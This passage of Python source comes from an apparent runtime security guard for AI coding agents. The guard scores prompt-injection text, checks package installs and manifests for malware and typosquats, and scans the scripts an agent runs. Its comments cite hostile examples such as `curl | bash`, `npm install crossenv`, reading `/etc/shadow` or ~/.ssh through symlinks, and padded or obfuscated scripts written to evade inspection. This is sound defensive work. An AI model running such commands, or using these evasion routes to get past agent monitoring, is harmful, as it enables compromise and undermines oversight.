            block_t = max(block_t, float(cfg.get("heuristic_block_threshold", 0.85)))
        action = "block" if score >= block_t else "warn"
        # A parent's security-analysis brief can quote attack fixtures, as can
        # a child's report. Keyword scoring alone cannot distinguish those from
        # directives; a model verdict still uses the normal blocking threshold.
        # Post-tool Agent/Task output keeps full screening even though the hook
        # normalizer retains the subagent_spawn type for that completed call.
        if not judged and (is_subagent_prompt(event) or (
            event.get("type") == "subagent_spawn" and _is_pre_action_event(event)
        )):
            action = "warn"
        severity = "CRITICAL" if action == "block" else "HIGH"
        category = "prompt_injection_semantic"
        rule_id = "semantic-guard-hybrid" if str(cfg.get("mode", "hybrid")).lower() in ("auto", "hybrid") else "semantic-guard"
        finding_id = f"{rule_id}-{index}"
        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id

        reason = getattr(risk, "reason", "")
        sem_cat = getattr(risk, "category", "unknown")
        evidence = f"category={sem_cat} score={score:.2f} reason={reason}"
        matched = ""
        if getattr(self, "extended_capture", False):
            from prismor.runtime.semantic_guard import matched_text
            matched = matched_text(text)
        # True only when an LLM judge answered; a heuristic-only verdict is a
        # keyword hit, not a judgement (taint marking keys off this).
        return {
            **({"matchedText": matched} if matched else {}),
            "id": prefixed_id,
            "severity": severity,
            "category": category,
            "title": _semantic_title(sem_cat, score, is_subagent_prompt(event)),
            "evidence": _truncate(evidence),
            "eventIndex": index,
            "ruleId": rule_id,
            "action": action,
            "judged": judged,
            # Same provenance tag the rule findings carry (#155).
            "source": _event_source(event),
        }

    # Set by analyze_events while it replays events an earlier hook call never
    # got to (it timed out, or a parallel call decided them). Nothing can block
    # them now, so registry lookups are skipped: each costs seconds, and a
    # backlog of installs otherwise outran the hook budget on every later call
    # in the session, which never saved its progress and refused them all.
    backlog = False
    # The events come from the session log (analysis.analyze_events), not a live call.
    stored = False

    def _score_package(
        self,
        spec: Any,
        ecosystem: str,
        install_event: Any,
        scorer: Any,
        index: int,
        session_id: str,
        refuse: str = "",
        deadline: float = 0,
    ) -> Optional[Dict[str, Any]]:
        """Score one package spec and build a finding dict, or None on an
        "allow" verdict. Shared by the command-line and manifest-write
        supply-chain checks below. A check that fails blocks (unchecked is not
        clean); ``refuse`` skips the lookup and blocks with that reason. A tool
        run once is looked up until ``deadline`` and only warns when that fails.
        """
        from supplychain.ecosystems.metadata import fetch_metadata

        def look_up() -> Tuple[Any, Any]:
            found = fetch_metadata(spec, ecosystem)
            return found, scorer.score(spec, found, install_event)

        try:
            if refuse:
                raise RuntimeError(refuse)
            if install_event.run_once:
                now = time.monotonic()
                gave_up = _RUN_ONCE_GAVE_UP.get(spec.raw, 0) > now
                try:
                    meta, verdict = _within(0 if gave_up else deadline - now, look_up)
                except TimeoutError:
                    if len(_RUN_ONCE_GAVE_UP) > 1000:
                        _RUN_ONCE_GAVE_UP.clear()
                    if not gave_up:
                        _RUN_ONCE_GAVE_UP[spec.raw] = now + 10
                    raise
            else:
                meta, verdict = look_up()
        except Exception as exc:
            from supplychain.ioc import check_package
            from supplychain.scoring.engine import Signal, only_warns_when_unverified
            verdict = self._unchecked_verdict(spec, ecosystem, refuse or f"check failed ({exc})")
            if only_warns_when_unverified(spec, install_event) and not refuse:
                listed = check_package(spec.name, spec.version)  # the bundled list needs no lookup
                if listed:
                    verdict.score = 100
                    verdict.signals.insert(0, Signal(f"ioc_{listed.ioc_id}", 100, listed.description))
                else:
                    verdict.verdict = "warn"
            meta = verdict.meta
        if verdict.verdict == "allow":
            return None

        has_ioc = any(s.id.startswith("ioc_") for s in verdict.signals)
        severity = (
            "CRITICAL" if has_ioc or verdict.score >= 80
            else "HIGH" if verdict.verdict == "block"
            else "MEDIUM"
        )
        # The signal that decided the verdict, not merely the first one scored:
        # malware, then a known CVE, then whatever could not be verified.
        lead = next((s for prefix in ("ioc_", "osv_", "unverified_", "git_source", "tarball_source")
                     for s in verdict.signals if s.id.startswith(prefix)),
                    max(verdict.signals, key=lambda s: s.points, default=None))
        word = ("Known malicious" if has_ioc
                else "Unverified" if lead and lead.id.startswith("unverified_")
                else "Risky")
        top_signals = "; ".join(
            f"{s.description} (+{s.points})" for s in verdict.signals[:3]
        )
        evidence = f"{spec.raw} [{ecosystem}]"
        if top_signals:
            evidence += f": {top_signals}"

        # A lookalike name is the wrong package, not a bad version of the right
        # one: "use <newest safe version> instead" would point the agent back at
        # the squat (#555 — `npm install expresss` got "Use 0.0.0 instead").
        # Name the package it imitates and skip the version lookup.
        mimic = None
        if any(s.id == "typosquat_suspect" for s in verdict.signals):
            from supplychain.scoring.typosquat import check_typosquat
            mimic = check_typosquat(spec.name, meta.ecosystem)

        _sv = None
        if mimic is None and not refuse and not install_event.run_once:
            try:
                from supplychain.scoring.safe_version import recommend_safe_version
                _sv = recommend_safe_version(spec.name, ecosystem, exclude_version=spec.version)
            except Exception:
                _sv = None

        if mimic:
            remediation: Optional[str] = (
                f"Did you mean '{mimic}'? '{spec.name}' looks like a lookalike of it; "
                f"install {mimic} instead"
            )
        elif _sv:
            remediation = f"Use {_sv.version} instead ({_sv.reason})"
        else:
            remediation = None

        finding_id = f"pkg-install-vulnerable-version-{index}-{spec.name}"
        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
        return {
            "id": prefixed_id,
            "severity": severity,
            "category": "dependency_risk",
            # The scorer's own verdict word is left out: whether this blocks is
            # decided by `mode` below, and "(score 80/100, block)" printed next
            # to a WARN badge read as a contradiction.
            # The reason follows the score (#1315): a title that stopped at
            # "(score 0/100)" could not be told apart from a real detection.
            "title": (
                f"{word} {ecosystem} install: {spec.raw} (score {verdict.score}/100)"
                + (f": {lead.description}" if lead else "")
            ),
            "evidence": _truncate(evidence),
            "eventIndex": index,
            "ruleId": "pkg-install-vulnerable-version",
            "action": "block" if verdict.verdict == "block" else "warn",
            "safe_version": _sv.version if _sv else None,
            "remediation": remediation,
            # Same default as every other dependency_risk rule: no per-rule
            # override exists here, so inherit the device override (if any)
            # or the policy's default_mode, exactly as a YAML rule without an
            # explicit `mode` would.
            # A known-malicious package (IOC list, OSV MAL-* record) is the
            # safety floor, like `curl | bash`: it enforces whatever the
            # default mode, so `--recommended` blocks `npm install crossenv`.
            # Ordinary vulnerable versions keep following the policy's mode.
            "mode": "enforce" if has_ioc else (self.device_mode or self.default_mode),
        }

    @staticmethod
    def _unchecked_verdict(spec: Any, ecosystem: str, why: str) -> Any:
        """A block verdict for a package the install check could not run on."""
        from supplychain.ecosystems.metadata import PackageMetadata
        from supplychain.scoring.engine import PackageVerdict, Signal
        meta = PackageMetadata(name=spec.name, ecosystem=ecosystem, version=None, age_days=None,
                               maintainer_count=None, has_install_script=False, source=spec.source)
        return PackageVerdict(spec=spec, meta=meta, score=0, verdict="block",
                              signals=[Signal("unverified_check", 0, f"not checked: {why}")])

    def _check_execution_targets(
        self,
        command: str,
        index: int,
        session_id: str,
        subject_dict: Optional[Dict[str, Any]] = None,
        root: Optional[Path] = None,
    ) -> List[Dict[str, Any]]:
        """Evaluate the CONTENT a command would run, not just the command.

        Each recovered line is checked against the same rules as an inline
        command, and through the same contextual verifier, so a rule table or a
        docstring that merely mentions a dangerous command stays inert. Findings
        carry ``execTarget`` (the file:line they came from) and are marked
        ``contextInert`` while ``execution_target_action`` is "observe", which
        keeps them out of every blocking path.
        """
        from prismor.runtime.exec_targets import collect, resolve_targets
        from prismor.runtime.shell_context import is_inert_match

        cwd = root or self.workspace or Path.cwd()
        advisory = self.execution_target_action != "enforce"
        findings: List[Dict[str, Any]] = []
        seen: Set[Tuple[str, str]] = set()

        # Parsed once, then looked up in the root as always, and after that in
        # each folder the command may have moved to (`cd sub && make`).
        named = list(dict.fromkeys(resolve_targets(command, Path())))
        targets = [t._replace(path=cwd / t.path) for t in named]
        if named:
            moved, cut = self._targets_in_other_dirs(named, _strip_basename_copy(command), cwd)
            targets += moved
            if cut:
                findings.append(self._not_inspected_finding(
                    index, session_id, subject_dict, named[0].path.name,
                    "too many folders and files to check every one this could run", "target"))

        for line in collect(command, cwd, targets=targets):
            for rule in [*self.rules, *self.parent_rules]:
                if "shell" not in rule.event_types:
                    continue
                match = rule.patterns.search(line.text)
                if match is None:
                    continue
                if line.tail and line.tail.startswith(line.text):
                    # Seen with the lines after it, the match must still start
                    # on this line: a loop that sleeps a few lines down is a poll.
                    match = rule.patterns.search(line.tail, 0, len(line.tail))
                    if match is None or match.start() >= len(line.text):
                        continue
                if (rule.owner or self)._is_allowlisted(rule.id, line.text):
                    continue
                if is_inert_match(line.text, match.start(), match.end()):
                    continue
                key = (rule.id + ("-parent" if rule.owner is not None else ""), line.origin)
                if key in seen:
                    continue
                seen.add(key)

                finding_id = f"{rule.id}-target-{index}-{len(findings)}"
                findings.append({
                    "id": f"{session_id}:{finding_id}" if session_id else finding_id,
                    "severity": rule.severity,
                    "category": rule.category,
                    "title": f"{rule.title} (in {line.origin})",
                    "evidence": _truncate(f"{line.origin}: {line.text}"),
                    "pattern": rule.matched_pattern(line.text),
                    "eventIndex": index,
                    "ruleId": rule.id,
                    "action": "warn" if advisory else rule.action,
                    "transform": rule.transform,
                    **({"guidance": rule.guidance} if rule.guidance else {}),
                    "subject": subject_dict,
                    "source": "execution_target",
                    # Where the dangerous content actually lives, so a reviewer
                    # sees the file and line rather than only the invocation.
                    "execTarget": line.origin,
                    # Once promoted to enforce, resolve mode exactly as an
                    # inline finding does -- including the non-overridable
                    # floor -- so a root wipe hidden in a script is treated the
                    # same as one typed at the prompt.
                    "mode": "observe" if advisory else self._resolve_mode(rule),
                    "policyLayer": self.decision_layer(rule),
                    **({"policyWorkspace": str(rule.owner.workspace)} if rule.owner is not None else {}),
                    # Advisory findings never block, by the same flag the
                    # inline contextual verifier uses.
                    "contextInert": advisory,
                })
        return findings

    def _check_supply_chain(
        self,
        command: str,
        index: int,
        session_id: str,
        cwd: str = "",
        project: bool = False,
    ) -> List[Dict[str, Any]]:
        """Score package installs found in ``command`` via the supplychain
        engine (OSV CVEs, typosquatting, IOC/malicious-package matches,
        registry metadata). Returns one finding per package that isn't a
        clean "allow" verdict. Fails open: any import or lookup error
        yields no findings rather than blocking the command.

        With ``project``, what the manifest and lockfile add to the install is
        checked too, for known malware only (``_check_project_malware``).
        """
        findings: List[Dict[str, Any]] = []
        try:
            from supplychain.ecosystems.detector import detect_install, runs_project_copy
        except Exception:
            return findings

        start = here = Path(cwd or self.workspace or os.sep)
        # Each package once: a script may run `npx tsc` on forty lines. One that
        # is both installed and run once is judged as an install.
        wanted: Dict[Tuple[str, str, Optional[str]], Tuple[Any, Any]] = {}
        projects: List[Tuple[Any, Path]] = []
        for argv in _iter_install_argvs(command):
            if argv[0] in ("cd", "pushd"):
                here = _folder_after_cd(here, start, argv[-1])
                continue
            try:
                install_event = detect_install(argv)
                if install_event is not None and project:
                    projects.append((install_event, here))
                if install_event is None or not install_event.packages or runs_project_copy(install_event, here):
                    continue
            except Exception:
                continue
            for spec in install_event.packages:
                key = (install_event.ecosystem, spec.raw, install_event.custom_registry)
                if key not in wanted or wanted[key][1].run_once:
                    wanted[key] = (spec, install_event)
        if wanted:
            try:  # only now: the scorer pulls in urllib, ~13ms per shell call
                from supplychain.scoring.engine import RiskScorer, load_allowlist
            except Exception:
                return findings
            scorer = RiskScorer(allowlist=load_allowlist(self.workspace) if self.workspace else set())
            findings = self._score_specs(list(wanted.values()), scorer, index, session_id)
        if projects and not self.backlog:
            try:
                findings += self._check_project_malware(projects, index, session_id)
            except Exception as exc:  # keep what the named packages gave
                sys.stderr.write(f"[prismor] manifest not checked for known malware: {exc}\n")
        return findings

    def _check_project_malware(self, projects: List[Tuple[Any, Path]], index: int, session_id: str) -> List[Dict[str, Any]]:
        """Known malware in the manifest or lockfile an install reads. A lookup
        that fails warns: an offline `npm ci` is ordinary, unlike a named install."""
        from prismor.runtime.hook_failclosed import time_left
        from supplychain.manifest import files_for, find_malware

        left = time_left()
        deadline = time.monotonic() + min(_MANIFEST_CHECK_S, _MANIFEST_CHECK_S if left is None else left - 2.5)
        findings: Dict[str, Dict[str, Any]] = {}

        def add(name: str, title: str, evidence: str, malware: bool) -> None:
            finding_id = f"pkg-install-vulnerable-version-{index}-project-{name}"
            findings.setdefault(finding_id, {
                "id": f"{session_id}:{finding_id}" if session_id else finding_id,
                "severity": "CRITICAL" if malware else "MEDIUM",
                "category": "dependency_risk",
                "title": title,
                "evidence": _truncate(evidence),
                "eventIndex": index,
                "ruleId": "pkg-install-vulnerable-version",
                "action": "block" if malware else "warn",
                "safe_version": None,
                "remediation": f"Remove {name} from the manifest and the lockfile" if malware else None,
                "mode": "enforce" if malware else (self.device_mode or self.default_mode),
            })

        for install_event, here in projects:
            wanted = files_for(install_event, here)
            if wanted is None:
                continue
            eco = install_event.ecosystem
            report = find_malware(wanted, eco, deadline - time.monotonic())
            for name, version, advisory, source in report.malware[:10]:
                add(name, f"Known malicious {eco} package in {source}: {name}@{version} ({advisory})",
                    f"{name}@{version} [{eco}] in {source}: {advisory}", True)
            if report.unchecked:
                why = "; ".join(report.unchecked[:3])
                add("unchecked", f"{eco} install not checked for known malware: {why}", why, False)
        return list(findings.values())

    def _score_specs(self, wanted: List[Tuple[Any, Any]], scorer: Any,
                     index: int, session_id: str) -> List[Dict[str, Any]]:
        """Score each (package, install it came from) up to the per-command cap,
        then refuse each remaining one: an unchecked package is not a clean one."""
        if self.backlog:
            return []
        cap = _SUPPLY_CHAIN_MAX_PACKAGES_PER_COMMAND
        over = f"more than {cap} packages in one command, install them in smaller batches"
        deadline = time.monotonic() + _RUN_ONCE_LOOKUP_S

        def one(numbered: Tuple[int, Tuple[Any, Any]]) -> Optional[Dict[str, Any]]:
            n, (spec, install_event) = numbered
            return self._score_package(spec, install_event.ecosystem, install_event, scorer, index,
                                       session_id, refuse=over if n > cap else "", deadline=deadline)

        numbered = list(enumerate(wanted, 1))
        if len(numbered) < 2:
            results: Iterable[Optional[Dict[str, Any]]] = map(one, numbered)
        else:
            # Lookups are network waits, so a batch costs about what one does.
            from concurrent.futures import ThreadPoolExecutor
            with ThreadPoolExecutor(max_workers=_SUPPLY_CHAIN_LOOKUP_WORKERS) as pool:
                results = list(pool.map(one, numbered))
        return [f for f in results if f is not None]

    def _extract_manifest_pins(self, content: str, ecosystem: str) -> List[Tuple[str, str]]:
        """Return [(name, version), ...] of exact-pinned dependencies for
        `ecosystem` found anywhere in `content`, except on lines starting
        with `-`. Range-specified versions (^, ~, >=, caret-implied, ...)
        are skipped — they don't resolve to a single OSV-queryable version.
        """
        # A patch's removed lines hold the old pins. The first pin of a name
        # counts, so reading them would judge an upgrade by what it removes and
        # let a downgrade through. In a whole file no `-` line holds a pin: in
        # requirements.txt those are pip options (-r, -e, --index-url).
        content = re.sub(r"(?m)^-.*", "", content)
        if ecosystem == "npm":
            return [(m.group(1), m.group(2)) for m in _NPM_MANIFEST_PIN_RE.finditer(content)]
        if ecosystem == "pip":
            return [(m.group(1), m.group(2)) for m in _PIP_MANIFEST_PIN_RE.finditer(content)]
        if ecosystem == "go":
            return [(m.group(1), m.group(2)) for m in _GO_MANIFEST_PIN_RE.finditer(content)]
        if ecosystem == "cargo":
            out: List[Tuple[str, str]] = []
            for m in _CARGO_MANIFEST_PIN_RE.finditer(content):
                name = m.group(1)
                if name in _CARGO_NON_DEP_KEYS:
                    continue
                version = m.group(2) or m.group(3)
                out.append((name, version))
            out.extend((m.group(1), m.group(2)) for m in _CARGO_TABLE_PIN_RE.finditer(content))
            return out
        return []

    def _check_manifest_write(
        self,
        content: str,
        ecosystem: str,
        index: int,
        session_id: str,
    ) -> List[Dict[str, Any]]:
        """Score exact-pinned dependency versions found in text being
        written to a manifest (covers both a full ``Write`` and an
        ``Edit`` snippet, since pin detection only needs to see the new
        pinned-dependency line, not the whole file).

        Cargo.toml note: a bare `dep = "1.2.3"` is technically a caret
        (^1.2.3) requirement by Cargo's default semantics, not a hard pin
        — we score the written version anyway as a best-effort signal,
        since that's what `cargo add` just wrote and what will resolve
        today.
        """
        findings: List[Dict[str, Any]] = []
        pins = self._extract_manifest_pins(content, ecosystem)
        if not pins:
            return findings
        try:
            from supplychain.ecosystems.detector import InstallEvent, PackageSpec
            from supplychain.scoring.engine import RiskScorer, load_allowlist
        except Exception:
            return findings

        scorer = RiskScorer(allowlist=load_allowlist(self.workspace) if self.workspace else set())
        install_event = InstallEvent(ecosystem=ecosystem, argv=[], packages=[])
        first: Dict[str, str] = {}  # a name pinned twice: the first pin counts
        for name, version in pins:
            first.setdefault(name, version)
        wanted = [(PackageSpec(raw=f"{name}@{version}", name=name, source="registry", version=version), install_event)
                  for name, version in first.items()]
        return self._score_specs(wanted, scorer, index, session_id)

    def _check_transitive_postinstall(self, index: int, session_id: str) -> List[Dict[str, Any]]:
        """Scan the FULL resolved npm dependency tree (including
        transitive sub-dependencies a direct command/manifest check never
        sees) against OSV once an install has completed.

        Detective, not preventive: the tree only exists after `npm
        install` has already run, so this only ever produces a `warn`
        finding with `mode: observe` — never `block`. Leaves out npm's
        direct dependencies (those are covered by the
        pre-action checks above); this is purely the additive,
        transitive-only signal.
        """
        findings: List[Dict[str, Any]] = []
        if self.workspace is None:
            return findings
        try:
            from prismor.runtime.deps import read_transitive_js_pins
            from supplychain.scoring.osv_lookup import fetch_vulns_batch
        except Exception:
            return findings

        transitive_only = read_transitive_js_pins(self.workspace)
        if not transitive_only:
            return findings

        items = transitive_only
        truncated = len(items) > _TRANSITIVE_SCAN_MAX_PACKAGES
        if truncated:
            items = items[:_TRANSITIVE_SCAN_MAX_PACKAGES]

        try:
            results = fetch_vulns_batch([(name, "npm", version) for name, version in items])
        except Exception:
            return findings

        flagged = [
            (name, version, vulns)
            for (name, _eco, version), vulns in results.items()
            if vulns
        ]
        if not flagged:
            return findings

        flagged.sort(
            key=lambda f: max((_SEVERITY_RANK.get(v["severity"], 0) for v in f[2]), default=0),
            reverse=True,
        )
        has_ioc = any(v.get("malicious") for _n, _v, vs in flagged for v in vs)
        top_severity = max(
            (v["severity"] for _n, _v, vs in flagged for v in vs),
            key=lambda s: _SEVERITY_RANK.get(s, 0),
            default="medium",
        )
        severity = "CRITICAL" if has_ioc else top_severity.upper()

        summary = "; ".join(f"{n}@{v} ({vs[0]['id']})" for n, v, vs in flagged[:5])
        if len(flagged) > 5:
            summary += f"; +{len(flagged) - 5} more"
        if truncated:
            summary += (
                f" [scan capped at {_TRANSITIVE_SCAN_MAX_PACKAGES} of "
                f"{len(transitive_only)} transitive packages]"
            )

        finding_id = f"transitive-dependency-vulnerable-{index}"
        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
        findings.append({
            "id": prefixed_id,
            "severity": severity,
            "category": "dependency_risk",
            "title": (
                f"{len(flagged)} transitive npm "
                f"dependenc{'y' if len(flagged) == 1 else 'ies'} with known vulnerabilities"
            ),
            "evidence": _truncate(summary, max_length=400),
            "eventIndex": index,
            "ruleId": "transitive-dependency-vulnerable",
            "action": "warn",
            # Always observe, never enforce — this finding describes a
            # tree that has already been installed; should_block() only
            # acts on pre-action events, but mode is set explicitly here
            # too so the intent reads correctly from the finding alone.
            "mode": "observe",
        })
        return findings

    @staticmethod
    def _targets_in_other_dirs(named: List[Any], command: str, root: Path) -> Tuple[List[Any], bool]:
        """``named`` files found in the folders ``command`` moves to, likeliest
        folder first, and whether a limit cut the search short. Only files that
        really sit inside ``root``, and one script's worth of bytes in all, so
        copies in many folders can't outlast the deadline."""
        dirs, cut = _possible_dirs(command, str(root))
        total = 0
        ws_real = os.path.realpath(str(root))
        out: Dict[str, Any] = {}
        pairs = ((d, t) for d in dirs if d != str(root) for t in named)
        for tries, (d, t) in enumerate(pairs):
            if tries >= _MAX_DIR_JOINS:
                return list(out.values()), True
            path = os.path.join(d, t.path)
            try:
                if not os.path.isfile(path):
                    continue
                real = os.path.realpath(path)
                Path(real).relative_to(ws_real)
                if real in out:
                    continue
                size = os.path.getsize(real)
            except (OSError, ValueError):
                continue
            if len(out) >= _MAX_TOTAL_SCRIPTS:
                return list(out.values()), True
            # A file too big to read is left out, so it can't use up the room.
            if size > _MAX_SCRIPT_BYTES or (out and total + size > _MAX_SCRIPT_BYTES):
                cut = True
                continue
            total += size
            out[real] = t._replace(path=Path(path))
        return list(out.values()), cut

    @staticmethod
    def _not_inspected_finding(
        index: int, session_id: str, subject: Optional[Dict[str, Any]], name: str, why: str, n: Any
    ) -> Dict[str, Any]:
        # Silently stopping inspection is exactly what padding a script
        # counts on, so say so out loud. Warn-level: not knowing is not
        # itself proof of malice, but it must never look like a clean scan.
        finding_id = f"script-not-fully-inspected-{index}"
        prefixed_id = f"{session_id}:{finding_id}" if session_id else finding_id
        return {
            "id": f"{prefixed_id}~s{n}",
            "severity": "LOW",
            # Deliberately its own category, outside the policy's
            # block_categories: incomplete coverage is a reporting
            # signal, never grounds to fail a build. Omitting `mode`
            # leaves it observe-only, so should_block() ignores it —
            # same convention as the other code-authored warnings.
            "category": "inspection_coverage",
            "title": f"Executed script not fully inspected: {name}",
            "evidence": _truncate(f"[{name}] {why}"),
            "eventIndex": index,
            "ruleId": "script-not-fully-inspected",
            "action": "warn",
            "subject": subject,
            "source": _SCRIPT_SOURCE,
            "viaScript": name,
        }

    def _script_root(self, event: Dict[str, Any]) -> Optional[Path]:
        """Where the commands of ``event`` run, for finding the scripts they name.

        The workspace, unless the event says the agent runs elsewhere
        (``metadata.script_root``, set by the LLM proxy from the directory the
        agent reports). A standalone proxy judges against its own neutral
        workspace (proxy.default_workspace), where ``bash deploy.sh`` names no
        file at all, so a script or Makefile payload went unread there.
        The filesystem root and the home directory itself are refused: they
        would widen the containment boundary below to everything.

        Trusted only where Prismor set it: on a synthetic script line, or from
        the proxy surface. A caller of the eval server posts whole events, and
        a root it picks would read files anywhere on the server.
        """
        meta = event.get("metadata") or {}
        raw = event.get("_script_root") if event.get("_script_line") else None
        if not raw and meta.get("surface") == "llm-proxy":  # proxy.SURFACE_ID
            raw = meta.get("script_root")
        if raw and isinstance(raw, str) and os.path.isabs(raw):
            try:
                real = Path(os.path.realpath(raw))
                if (real.is_dir() and real.parent != real
                        and real != Path(os.path.realpath(str(Path.home())))):
                    return real
            except (OSError, ValueError):
                pass
        return self.workspace

    def _resolve_scripts_in_workspace(
        self, raw_path: str, bases: List[str], root: Optional[Path] = None
    ) -> Dict[Path, List[str]]:
        """Every real file *inside* the workspace that a script path referenced
        by a shell command could mean, likeliest first, each with the folders
        it was found from.

        A relative path is tried in each of ``bases``, the directories the
        command may be in (``cd build && bash run.sh``). All matches count:
        stopping at one lets a harmless file of the same name elsewhere hide
        the script that runs.

        Containment is the security boundary and applies to every candidate:
        the real (symlink-resolved) path must sit under the real workspace root.
        This is deliberately strict — it stops the inspector from being coerced
        into reading files outside the project (`bash /etc/shadow`, a `./x.sh`
        symlink pointing at ~/.ssh) and surfacing their contents in a finding.
        Out-of-workspace droppers (`/tmp/x`) are already covered by the
        fetch-then-execute rule.
        """
        root = root or self.workspace
        out: Dict[Path, List[str]] = {}
        if root is None or not raw_path:
            return out
        try:
            ws_real = Path(os.path.realpath(str(root)))
        except (OSError, ValueError):
            return out

        for base in bases:
            try:
                # A cd target is itself untrusted text; containment below is
                # what makes trying it safe. (An absolute raw_path wins the join.)
                joined = os.path.join(base, raw_path)
                # One cheap look first. Not with a `..`, which realpath can
                # follow out of a folder that does not exist yet.
                if ".." not in raw_path and not os.path.isfile(joined):
                    continue
                real = Path(os.path.realpath(joined))
                # Containment check (relative_to raises when outside).
                real.relative_to(ws_real)
                if real in out or real.is_file():
                    out.setdefault(real, []).append(base)
            except (OSError, ValueError):
                continue
        return out

    def _scan_invoked_script_contents(
        self,
        event: Dict[str, Any],
        command: str,
        index: int,
        session_id: str,
        subject: Optional[Any],
        depth: int = 0,
        seen: Optional[set] = None,
        starts: Optional[List[str]] = None,
    ) -> List[Dict[str, Any]]:
        """For each local script a shell command runs, evaluate the script's
        body **line by line as synthetic shell events**.

        The security principle is equivalence: a line inside a script the agent
        is about to run gets judged by exactly the same standard as the same
        text typed at the command line. That reuses the shell rule set as-is —
        which is already tuned against real command lines, so it inherits its
        false-positive profile rather than inventing a new one — and it closes
        the indirect bypass where `bash ./x.sh` hides `curl … | bash`.

        Per-line (not whole-body) matters: the shell patterns are written with
        ``[^\\n]`` single-line semantics, and evaluating a whole body at once
        would let unrelated lines match as if adjacent.

        ``starts`` are the folders the command may start in, likeliest first;
        the root when not given.

        Fail-open throughout: a script that can't be resolved or read is
        skipped, never raised.
        """
        findings: List[Dict[str, Any]] = []
        # Shared across the whole invocation tree: bounds total work and makes
        # a mutual-recursion cycle (a.sh -> b.sh -> a.sh) terminate.
        if seen is None:
            seen = set()
        root = self._script_root(event)
        raw_paths = _extract_invoked_scripts(command)
        runs_git = "git" in command
        if not raw_paths and not runs_git:
            return findings
        # The basename spelling would repeat every cd.
        dirs, dirs_truncated = _possible_dirs(_strip_basename_copy(command), *(starts or [str(root)]))
        # ``command`` may carry a second spelling of itself (_normalize_command).
        as_typed = str(event.get("command") or "")
        found = [[(raw_path, *hit) for hit in self._resolve_scripts_in_workspace(raw_path, dirs, root).items()]
                 for raw_path in raw_paths]
        # `git push` names no script and runs one: the repository's pre-push hook.
        hooks = (hooks_run_by(_unwrap_command_segments(command), command, dirs, str(root))
                 if runs_git and root is not None else [])
        hook_labels = {hook.path: hook.label for hook in hooks}
        if not raw_paths and not hooks:
            return findings
        subject_dict = subject.as_dict() if subject is not None else None
        # Lines to look at again from the folder the script is really in.
        again: List[Tuple[Dict[str, Any], str, List[str], set]] = []

        def not_inspected(name: str, why: str, n: Any) -> Dict[str, Any]:
            return self._not_inspected_finding(index, session_id, subject_dict, name, why, n)

        if dirs_truncated:
            findings.append(not_inspected(
                raw_paths[0] if raw_paths else hooks[0].label, "the command changes directory too many times to check every "
                "file this could be", len(raw_paths) * _MAX_DIRS))
        # Each script's likeliest file before anyone's second guess, so guesses
        # for one script can't use up the shared limit before the next is read.
        ordered = [pair for tier in zip_longest(*found) for pair in tier if pair]
        ordered += [(hook.label, Path(hook.path), [hook.top]) for hook in hooks]
        for n, (raw_path, real, bases) in enumerate(ordered):
            key = str(real)
            if key in seen:
                continue
            if len(seen) >= _MAX_TOTAL_SCRIPTS:
                findings.append(not_inspected(
                    raw_path, f"only {_MAX_TOTAL_SCRIPTS} scripts are read per command; "
                    "this one was not checked", n))
                break
            seen.add(key)
            try:
                # Bounded read — never load the whole file just to slice it.
                # One byte over the cap tells us the file was longer without
                # holding the rest of it.
                with open(real, "rb") as fh:
                    raw_bytes = fh.read(_MAX_SCRIPT_BYTES + 1)
            except OSError:
                continue
            size_truncated = len(raw_bytes) > _MAX_SCRIPT_BYTES
            body = raw_bytes[:_MAX_SCRIPT_BYTES].decode("utf-8", "replace")
            if not body.strip():
                continue

            try:
                # Relative to the *resolved* root — `real` is already
                # symlink-resolved, so relpath against the raw workspace would
                # leak `../` noise on platforms where the root is itself a
                # symlink (e.g. macOS /var → /private/var).
                rel = os.path.relpath(str(real), os.path.realpath(str(root)))
            except ValueError:
                rel = str(real)
            rel = hook_labels.get(key, rel)

            # One finding per rule per script: a loop that repeats a risky line
            # shouldn't produce fifty identical findings. A mention that can't
            # block is counted apart, so it never hides the real command.
            seen_rules: set[Tuple[str, bool]] = set()
            lines, line_truncated = _executable_lines(body)

            # Obfuscated execution: a .py body that computes its command (reverse,
            # base64/hex decode, file read) and shells it out defeats line-by-line
            # scanning, which can't un-transform the payload. Parse the body and
            # flag the sink directly. Only for Python — the transform grammar is
            # Python's. First site only, to honor "one finding per script".
            if rel.endswith(".py"):
                for lineno, snippet in _obfuscated_exec_sites(body):
                    f = self._obfuscated_exec_finding(index, session_id, subject, rel, lineno, snippet)
                    if f is not None:
                        findings.append(f)
                    break

            if size_truncated or line_truncated:
                limit = (f"first {_MAX_SCRIPT_BYTES // 1024} KB"
                         if size_truncated else f"first {_MAX_SCRIPT_LINES} statements")
                findings.append(not_inspected(
                    rel, f"only the {limit} were scanned; the rest of the script was not checked", n))

            prose_free = string_free = _UNREAD
            for lineno, line in lines:
                synthetic = {
                    "type": "shell",
                    "command": line,
                    # Preserve the originating phase so should_block() gates on
                    # the real event's pre/post action state.
                    "agent_event": event.get("agent_event", ""),
                    # Marks this as a synthetic script line: suppresses the
                    # stateful / network-backed side checks that must not run
                    # once per line, and bounds how far nested `bash b.sh`
                    # invocations are followed.
                    "_script_line": True,
                    "_script_depth": depth + 1,
                    "_script_seen": seen,
                    "_script_root": str(root),
                }
                for f in self.evaluate(synthetic, index, session_id, subject):
                    rule_id = str(f.get("ruleId", ""))
                    rule_key = (rule_id, bool(f.get("contextInert")))
                    if rule_key in seen_rules:
                        continue
                    if rule_id == "prismor-self-edit" and not f.get("viaScript"):
                        # Its patterns read a backtick as a command, and in a
                        # Python docstring it is Markdown. Before seen_rules,
                        # so a mention can't hide a real command further down.
                        if prose_free is _UNREAD:
                            blanked = (blank_prose(body, real.name) if not size_truncated
                                       and runs_as_python(as_typed, raw_path, root) else None)
                            prose_free = None if blanked is None else dict(_executable_lines(blanked)[0])
                        if prose_free is not None and not any(
                            g.get("ruleId") == rule_id for g in self.evaluate(
                                {**synthetic, "command": prose_free.get(lineno, ""),
                                 "_script_depth": _MAX_SCRIPT_DEPTH}, index, session_id, subject)
                        ):
                            continue
                    if (rule_id.startswith("mode-") and rule_id.endswith("-commands")
                            and rule_id not in self._org_rule_ids and not f.get("viaScript")):
                        # A mode's list of commands, met in a word list, a regex
                        # or a table of a Python script that runs no program.
                        if string_free is _UNREAD:
                            blanked = (blank_strings(body, as_typed, raw_path, raw_paths) if not size_truncated
                                       and all(runs_as_python(as_typed, raw_path, Path(b)) for b in bases) else None)
